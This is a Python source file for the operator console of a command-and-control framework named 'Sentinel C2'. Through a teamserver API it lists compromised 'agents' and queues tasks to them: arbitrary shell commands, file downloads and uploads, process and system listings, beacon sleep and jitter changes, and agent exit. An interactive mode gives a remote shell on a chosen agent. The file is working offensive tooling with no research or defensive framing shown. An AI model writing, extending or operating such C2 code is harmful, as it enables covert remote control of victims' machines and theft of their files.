#!/usr/bin/env python3
import argparse
import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any, Dict, Optional

DEFAULT_SERVER = os.environ.get("C2_SERVER", "http://127.0.0.1:8080")
DEFAULT_TOKEN = os.environ.get("C2_OPERATOR_TOKEN", "")


def api_request(server: str, token: str, method: str, path: str, body: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    url = server.rstrip("/") + path
    data = None
    headers = {"Authorization": f"Bearer {token}", "Accept": "application/json"}
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            raw = resp.read()
            if not raw:
                return {}
            return json.loads(raw.decode("utf-8"))
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", errors="replace")
        try:
            payload = json.loads(raw)
        except Exception:
            payload = {"error": raw}
        payload["_http_status"] = e.code
        return payload
    except urllib.error.URLError as e:
        return {"error": f"connection failed: {e}"}


def pp(obj: Any) -> None:
    print(json.dumps(obj, indent=2, ensure_ascii=False))


def cmd_status(args) -> int:
    pp(api_request(args.server, args.token, "GET", "/op/status"))
    return 0


def cmd_agents(args) -> int:
    pp(api_request(args.server, args.token, "GET", "/op/agents"))
    return 0


def cmd_agent(args) -> int:
    pp(api_request(args.server, args.token, "GET", f"/op/agents/{urllib.parse.quote(args.agent_id)}"))
    return 0


def parse_payload(args) -> Dict[str, Any]:
    if args.payload:
        return json.loads(args.payload)
    payload: Dict[str, Any] = {}
    for kv in args.arg or []:
        if "=" not in kv:
            raise SystemExit(f"invalid arg '{kv}', expected key=value")
        k, v = kv.split("=", 1)
        # try to parse JSON literals for numbers/bools/objects
        try:
            payload[k] = json.loads(v)
        except Exception:
            payload[k] = v
    # convenience: `task <id> shell "whoami"` or --cmd
    if args.cmd:
        payload["cmd"] = args.cmd
    if args.path:
        payload["path"] = args.path
    if args.content_b64:
        payload["content_b64"] = args.content_b64
    return payload


def cmd_task(args) -> int:
    payload = parse_payload(args)
    body = {"agent_id": args.agent_id, "type": args.type, "payload": payload}
    res = api_request(args.server, args.token, "POST", "/op/task", body)
    pp(res)
    if args.wait:
        task_id = res.get("task_id")
        if not task_id:
            return 1
        return wait_for_task(args.server, args.token, int(task_id), args.poll_interval, args.timeout)
    return 0


def wait_for_task(server: str, token: str, task_id: int, interval: float, timeout: float) -> int:
    deadline = time.time() + timeout
    while time.time() < deadline:
        res = api_request(server, token, "GET", f"/op/tasks/{task_id}")
        task = res.get("task", {})
        results = res.get("results", [])
        if task.get("status") == "completed" or results:
            pp(res)
            return 0
        time.sleep(interval)
    print(json.dumps({"error": "timeout waiting for task", "task_id": task_id}))
    return 2


def cmd_tasks(args) -> int:
    path = "/op/tasks"
    if args.agent_id:
        path += "?agent_id=" + urllib.parse.quote(args.agent_id)
    pp(api_request(args.server, args.token, "GET", path))
    return 0


def cmd_results(args) -> int:
    params = {}
    if args.task_id:
        params["task_id"] = str(args.task_id)
    if args.agent_id:
        params["agent_id"] = args.agent_id
    q = ("?" + urllib.parse.urlencode(params)) if params else ""
    pp(api_request(args.server, args.token, "GET", "/op/results" + q))
    return 0


def cmd_result(args) -> int:
    pp(api_request(args.server, args.token, "GET", f"/op/tasks/{args.task_id}"))
    return 0


def cmd_audit(args) -> int:
    path = f"/op/audit?limit={args.limit}"
    pp(api_request(args.server, args.token, "GET", path))
    return 0


def cmd_note(args) -> int:
    pp(api_request(args.server, args.token, "POST", f"/op/agents/{urllib.parse.quote(args.agent_id)}/note", {"note": args.note}))
    return 0


def cmd_tags(args) -> int:
    pp(api_request(args.server, args.token, "POST", f"/op/agents/{urllib.parse.quote(args.agent_id)}/tags", {"tags": args.tags}))
    return 0


def cmd_cancel(args) -> int:
    pp(api_request(args.server, args.token, "POST", f"/op/tasks/{args.task_id}/cancel", {}))
    return 0


def cmd_operators(args) -> int:
    if args.name:
        pp(api_request(args.server, args.token, "POST", "/op/operators", {"name": args.name, "role": args.role}))
    else:
        pp(api_request(args.server, args.token, "GET", "/op/operators"))
    return 0


def cmd_shell(args) -> int:
    """Interactive shell for a single agent: sends shell tasks and waits for output."""
    agent_id = args.agent_id
    print(f"Interactive shell for agent {agent_id}. Type 'exit' to quit, ':help' for local commands.")
    while True:
        try:
            cmdline = input(f"{agent_id}> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return 0
        if not cmdline:
            continue
        if cmdline in ("exit", "quit", ":q"):
            return 0
        if cmdline == ":help":
            print("Commands: any shell command; ':sysinfo'; ':ps'; ':sleep N'; ':jitter N'; ':exit-agent'; ':info'")
            continue
        if cmdline == ":sysinfo":
            ttype, payload = "sysinfo", {}
        elif cmdline == ":ps":
            ttype, payload = "ps", {}
        elif cmdline == ":info":
            pp(api_request(args.server, args.token, "GET", f"/op/agents/{urllib.parse.quote(agent_id)}"))
            continue
        elif cmdline.startswith(":sleep "):
            ttype, payload = "sleep", {"seconds": int(cmdline.split(None, 1)[1])}
        elif cmdline.startswith(":jitter "):
            ttype, payload = "jitter", {"percent": int(cmdline.split(None, 1)[1])}
        elif cmdline == ":exit-agent":
            ttype, payload = "exit", {}
        elif cmdline.startswith(":download "):
            ttype, payload = "download", {"path": cmdline.split(None, 1)[1]}
        elif cmdline.startswith(":upload "):
            # :upload <local_path> <remote_path>
            parts = cmdline.split(None, 2)
            if len(parts) != 3:
                print("usage: :upload <local_path> <remote_path>")
                continue
            local, remote = parts[1], parts[2]
            with open(local, "rb") as f:
                import base64
                content_b64 = base64.b64encode(f.read()).decode("ascii")
            ttype, payload = "upload", {"path": remote, "content_b64": content_b64}
        else:
            ttype, payload = "shell", {"cmd": cmdline}

        res = api_request(args.server, args.token, "POST", "/op/task", {"agent_id": agent_id, "type": ttype, "payload": payload})
        task_id = res.get("task_id")
        if not task_id:
            pp(res)
            continue
        out = api_wait(args.server, args.token, int(task_id), args.poll_interval, args.timeout)
        if out is None:
            print(f"[timeout] task {task_id} still pending")
            continue
        print_result(out)


def api_wait(server: str, token: str, task_id: int, interval: float, timeout: float) -> Optional[Dict[str, Any]]:
    deadline = time.time() + timeout
    while time.time() < deadline:
        res = api_request(server, token, "GET", f"/op/tasks/{task_id}")
        task = res.get("task", {})
        results = res.get("results", [])
        if task.get("status") == "completed" or results:
            return res
        time.sleep(interval)
    return None


def print_result(res: Dict[str, Any]) -> None:
    results = res.get("results") or []
    if not results:
        print("(no result)")
        return
    for r in results:
        err = r.get("error") or ""
        out = r.get("output") or ""
        if out:
            print(out.rstrip())
        if err:
            print(f"[error] {err}", file=sys.stderr)


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="operator", description="Sentinel C2 operator CLI")
    p.add_argument("--server", default=DEFAULT_SERVER, help="Teamserver base URL (env: C2_SERVER)")
    p.add_argument("--token", default=DEFAULT_TOKEN, help="Operator token (env: C2_OPERATOR_TOKEN)")
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("status", help="Teamserver status")
    s.set_defaults(func=cmd_status)

    s = sub.add_parser("agents", help="List agents")
    s.set_defaults(func=cmd_agents)

    s = sub.add_parser("agent", help="Show agent details")
    s.add_argument("agent_id")
    s.set_defaults(func=cmd_agent)

    s = sub.add_parser("task", help="Queue a task for an agent")
    s.add_argument("agent_id")
    s.add_argument("type", help="Task type (shell, sysinfo, ps, ls, cat, download, upload, sleep, jitter, cd, pwd, mkdir, rm, exit)")
    s.add_argument("arg", nargs="*", help="Payload key=value pairs (values parsed as JSON when possible)")
    s.add_argument("--payload", help="Raw JSON payload")
    s.add_argument("--cmd", help="Convenience: set payload.cmd")
    s.add_argument("--path", help="Convenience: set payload.path")
    s.add_argument("--content-b64", dest="content_b64", help="Convenience: set payload.content_b64")
    s.add_argument("--wait", action="store_true", help="Wait for result")
    s.add_argument("--poll-interval", type=float, default=1.0)
    s.add_argument("--timeout", type=float, default=60.0)
    s.set_defaults(func=cmd_task)

    s = sub.add_parser("tasks", help="List tasks")
    s.add_argument("--agent-id")
    s.set_defaults(func=cmd_tasks)

    s = sub.add_parser("results", help="List results")
    s.add_argument("--task-id", type=int)
    s.add_argument("--agent-id")
    s.set_defaults(func=cmd_results)

    s = sub.add_parser("result", help="Get a task and its results")
    s.add_argument("task_id", type=int)
    s.set_defaults(func=cmd_result)

    s = sub.add_parser("shell", help="Interactive shell for an agent")
    s.add_argument("agent_id")
    s.add_argument("--poll-interval", type=float, default=1.0)
    s.add_argument("--timeout", type=float, default=120.0)
    s.set_defaults(func=cmd_shell)

    s = sub.add_parser("audit", help="Show audit/events")
    s.add_argument("--limit", type=int, default=100)
    s.set_defaults(func=cmd_audit)

    s = sub.add_parser("note", help="Set agent note")
    s.add_argument("agent_id")
    s.add_argument("note")
    s.set_defaults(func=cmd_note)

    s = sub.add_parser("tags", help="Set agent tags (comma-separated)")
    s.add_argument("agent_id")
    s.add_argument("tags")
    s.set_defaults(func=cmd_tags)

    s = sub.add_parser("cancel", help="Cancel a pending task")
    s.add_argument("task_id", type=int)
    s.set_defaults(func=cmd_cancel)

    s = sub.add_parser("operators", help="List or create operators (admin)")
    s.add_argument("--name", help="Create operator with this name")
    s.add_argument("--role", default="operator", choices=["admin","operator","viewer"])
    s.set_defaults(func=cmd_operators)

    return p


def main() -> int:
    parser = build_parser()
    args = parser.parse_args()
    if not args.token:
        # try to read from DB-less config file if present
        token_file = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), ".operator_token")
        if os.path.exists(token_file):
            args.token = open(token_file).read().strip()
    if not args.token:
        print("error: operator token required (--token or C2_OPERATOR_TOKEN)", file=sys.stderr)
        return 2
    return args.func(args)


if __name__ == "__main__":
    raise SystemExit(main())
